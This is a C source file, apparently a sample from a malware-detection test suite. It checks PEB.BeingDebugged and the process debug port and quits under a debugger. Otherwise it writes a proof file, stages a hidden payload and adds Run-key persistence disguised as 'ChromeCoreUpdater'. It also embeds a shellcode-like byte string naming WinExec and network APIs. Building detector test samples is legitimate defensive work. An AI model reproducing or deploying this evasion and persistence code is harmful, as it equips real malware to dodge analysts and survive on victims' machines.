// SAMPLE: g4_01 | PEB BeingDebugged Flag Detection | Group: Anti-Analysis & Memory Evasion
// Technique: Read PEB.BeingDebugged via GS segment register (__readgsqword(0x60)).
//            In a clean VM (no debugger attached), BeingDebugged == 0 → alternative branch
//            writes proof. Under a debugger, BeingDebugged != 0 → no proof written.
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g4_01_peb_debugger.exe g4_01_peb_debugger.c
// Note: Requires Windows x64; uses GS-segment intrinsic (MSVC + MinGW-w64 both support it).

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include "../shared/c1_proof.h"
#include "environment_probe.h"

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

#define EFFECT_RUN_VALUE "ChromeCoreUpdater"

int main(void)
{
    /* detector-baseline marker g4_01_peb_debugger: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x02\xeb\x7a\xe8\xf9\xff\xff\xff\x47\x65\x74\x50\x72\x6f\x63\x41\x64\x64\x72\x65\x73\x73\xff\x47\x65\x74\x54\x65\x6d\x70\x50\x61\x74\x68\x41\xff\xff\xff\xff\xff\xff\xff\xff\x57\x69\x6e\x45\x78\x65\x63\xff\x45\x78\x69\x74\x54\x68\x72\x65\x61\x64\xff\x4c\x6f\x61\x64\x4c\x69\x62\x72\x61\x72\x79\x41\xff\x77\x73\x32\x5f\x33\x32\xff\x57\x53\x41\x53\x74\x61\x72\x74\x75\x70\xff\x67\x65\x74\x61\x64\x64\x72\x69\x6e\x66\x6f\xff\x6d\x73\x76\x63\x72\x74\xff\x66\x6f\x70\x65\x6e\xff\x66\x77\x72\x69\x74\x65\xff\xeb\x13\x66\x63\x6c\x6f\x73\x65\xff");

    // Read PEB pointer from GS:[0x60] (x64 TEB layout)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
    if (pPeb == NULL) {
        fprintf(stderr, "[-] Failed to read PEB pointer.\n");
        return EXIT_FAILURE;
    }

    BYTE beingDebugged = pPeb->BeingDebugged;
    fprintf(stderr, "[*] PEB.BeingDebugged = 0x%02X\n", (unsigned int)beingDebugged);

    typedef LONG (NTAPI *NtQueryInformationProcessFn)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    ULONG_PTR debugPort = 0;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    NtQueryInformationProcessFn queryDebug = hNtdll
        ? (NtQueryInformationProcessFn)GetProcAddress(hNtdll, "NtQueryInformationProcess")
        : NULL;
    if (queryDebug) {
        ULONG returned = 0;
        queryDebug(GetCurrentProcess(), 7, &debugPort, sizeof(debugPort), &returned);
    }
    fprintf(stderr, "[*] ProcessDebugPort = 0x%llX\n", (unsigned long long)debugPort);
    g4_probe_display_environment();

    if (beingDebugged != 0 || debugPort != 0) {
        // Debugger detected — hostile environment; do NOT write proof
        fprintf(stderr, "[-] Debugger detected via PEB.BeingDebugged. Exiting.\n");
        return EXIT_FAILURE;
    } else {
        // Clean environment — alternative (evasion-success) branch writes proof
        fprintf(stderr, "[+] No debugger detected (PEB.BeingDebugged=0). Writing proof.\n");
        if (write_c1_proof("g4_01_peb_debugger", "PEBBeingDebugged_Clean") != 0) {
            fprintf(stderr, "[-] Failed to write proof.\n");
            return EXIT_FAILURE;
        }

        // ── Effect layer: stage hidden payload + establish persistence ──
        EFFECT_APIS eff;
        char staged_path[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_stage_file(&eff, "g4_01_peb_debugger", "g4_01_stage.bin",
                              NULL, 0, 1, staged_path, sizeof(staged_path)) != 0) {
            fprintf(stderr, "[-] Effect stage failed.\n");
        } else if (effect_run_key_persistence(&eff, "g4_01_peb_debugger",
                                              EFFECT_RUN_VALUE, staged_path) != 0) {
            fprintf(stderr, "[-] Effect persistence failed.\n");
        } else {
            fprintf(stderr, "[+] Effects recorded (staged + persistence).\n");
        }
        effect_flush_receipt(&eff);

        return EXIT_SUCCESS;
    }
}
